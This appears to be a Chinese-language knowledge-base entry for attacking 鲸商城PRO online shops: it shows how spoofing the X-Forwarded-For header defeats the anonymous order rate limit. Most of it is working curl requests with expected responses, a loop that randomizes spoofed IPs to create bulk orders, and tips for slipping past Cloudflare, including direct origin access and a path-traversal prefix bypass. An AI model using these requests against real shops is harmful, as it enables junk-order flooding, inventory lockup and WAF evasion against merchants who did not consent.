# 鲸商城PRO /shopApi/Pay/order 下单频控 XFF 绕过（匿名无限下单）

同一产品另有登录失败锁定同样取 XFF（见 KB 条目 id=600），本条是**买家端匿名下单**面，同根因、不同利用点。

## 前置条件
- 目标为鲸商城PRO / 同类 ThinkPHP 8 商城，买家端 `/shopApi/*` 可用。
- 下单接口无需登录、无需 Cookie/Token（`contact` 仅作联系字段，不是身份）。
- 已知任一在售 `goods_key`（商品详情页/商品接口可取）与一条可用 `channel_id`（支付渠道列表，常见 7=易支付支付宝）。
- 目标可能在 Cloudflare 后：必须 `curl --noproxy '*'` 直连源站；请求间隔 ≥3.5s，否则吃 CF 1015/403 challenge。
- 注意部分商品有起购数量限制（如 `{"code":0,"msg":"商品起购数量2件"}`），quantity 不够会返回业务错误，别误判成频控。

## 接口
```
POST /shopApi/Pay/order HTTP/2
Host: <TARGET>
Content-Type: application/json

{"goods_key":"<goods_key>","quantity":2,"coupon_code":"","channel_id":<channel_id>,"contact":"probe01@example.com","query_password":"","extend":{}}
```
成功回显：
```json
{"code":1,"msg":"success","data":{"trade_no":"JR261108XXXXXX","total_amount":6.1,"payurl":"https://<TARGET>/shopApi/Pay/payment?trade_no=JR261108XXXXXX"}}
```
频控回显：
```json
{"code":0,"msg":"下单过于频繁,请稍后再试"}
```

## 复现三步（对照实验）

### 0) 基线：正常下单一次（取 contact 与商品）
```bash
curl -sk --noproxy '*' -X POST 'https://<TARGET>/shopApi/Pay/order' \
  -H 'Content-Type: application/json' \
  --data '{"goods_key":"<goods_key>","quantity":2,"coupon_code":"","channel_id":<channel_id>,"contact":"probe01@example.com","query_password":"","extend":{}}'
# => {"code":1,"msg":"success",...}   （首次通常可成功）
```

### 1) 同一来源继续下单 → 触发频控
```bash
# 同一真实出口、不带 XFF，换联系人也照样被拦
curl -sk --noproxy '*' -X POST 'https://<TARGET>/shopApi/Pay/order' \
  -H 'Content-Type: application/json' \
  --data '{"goods_key":"<goods_key>","quantity":2,"coupon_code":"","channel_id":<channel_id>,"contact":"probe02@example.com","query_password":"","extend":{}}'
# => {"code":0,"msg":"下单过于频繁,请稍后再试"}
```
判据：换 `contact` 仍被拦 ⇒ 计数键不是联系人。

### 2) 仅替换 X-Forwarded-For → 绕过并成功落单
```bash
curl -sk --noproxy '*' -X POST 'https://<TARGET>/shopApi/Pay/order' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 203.0.113.88' \
  --data '{"goods_key":"<goods_key>","quantity":2,"coupon_code":"","channel_id":<channel_id>,"contact":"probe03@example.com","query_password":"","extend":{}}'
# => {"code":1,"msg":"success","data":{"trade_no":"JR261108DFZ6U0","total_amount":6.1,"payurl":"..."}}
```
同一商品、同一渠道、距上一条 19 秒即成功 ⇒ 计数键 = 客户端可控的 XFF。

### 3) 批量放量骨架
```bash
for i in $(seq 1 20); do
  ip="203.0.$((RANDOM%254+1)).$((RANDOM%254+1))"
  curl -sk --noproxy '*' -X POST 'https://<TARGET>/shopApi/Pay/order' \
    -H 'Content-Type: application/json' \
    -H "X-Forwarded-For: $ip" \
    --data "{\"goods_key\":\"<goods_key>\",\"quantity\":2,\"coupon_code\":\"\",\"channel_id\":<channel_id>,\"contact\":\"probe$i@example.com\",\"query_password\":\"\",\"extend\":{}}"
  echo
  sleep 3.6
done
```
判读：每次返回 `code=1` + 新的 `trade_no` 即为成功建单（HTTP 状态码恒 200，不能只看状态码）。

## 判读与失败排查
- **判定成立**：同一 contact / 同一真实来源被「下单过于频繁」拦，仅换 XFF 立即 `success` 并生成新 `trade_no`；旧 XFF 再打仍被拦更佳（排除全局清理）。
- 换 XFF 仍频繁：服务端可能已改取 `REMOTE_ADDR`，或前置 nginx 用 `proxy_set_header X-Forwarded-For $remote_addr` 覆盖该头。
- 返回 HTML 403 / `cf-mitigated: challenge`：没绕开 Cloudflare，加 `--noproxy '*'`、必要时走 `/.well-known/..%2f` 前缀旁路（见 KB id=592）。
- 返回 1015/429：出口速率过高，拉长间隔或换出口。
- `商品起购数量N件` / `商品不存在`：是商品侧校验，不是频控，换 goods_key/quantity 后重测。
- `不支持的模型`（如对错误路径/方法）：先确认路径与控制器大小写。

## 影响与后续
- 频控形同虚设 ⇒ 匿名者可无限创建待支付订单：刷垃圾单、污染商户订单列表/客服工作量、占用库存与消息通知资源，并可作为优惠券/支付回调等其它业务逻辑攻击的放量通道。本条仅证明「频控可绕过 + 可落单」，不含支付成功。
- 关联：同产品登录锁定同根因见 KB id=600；订单检索面见 KB id=631。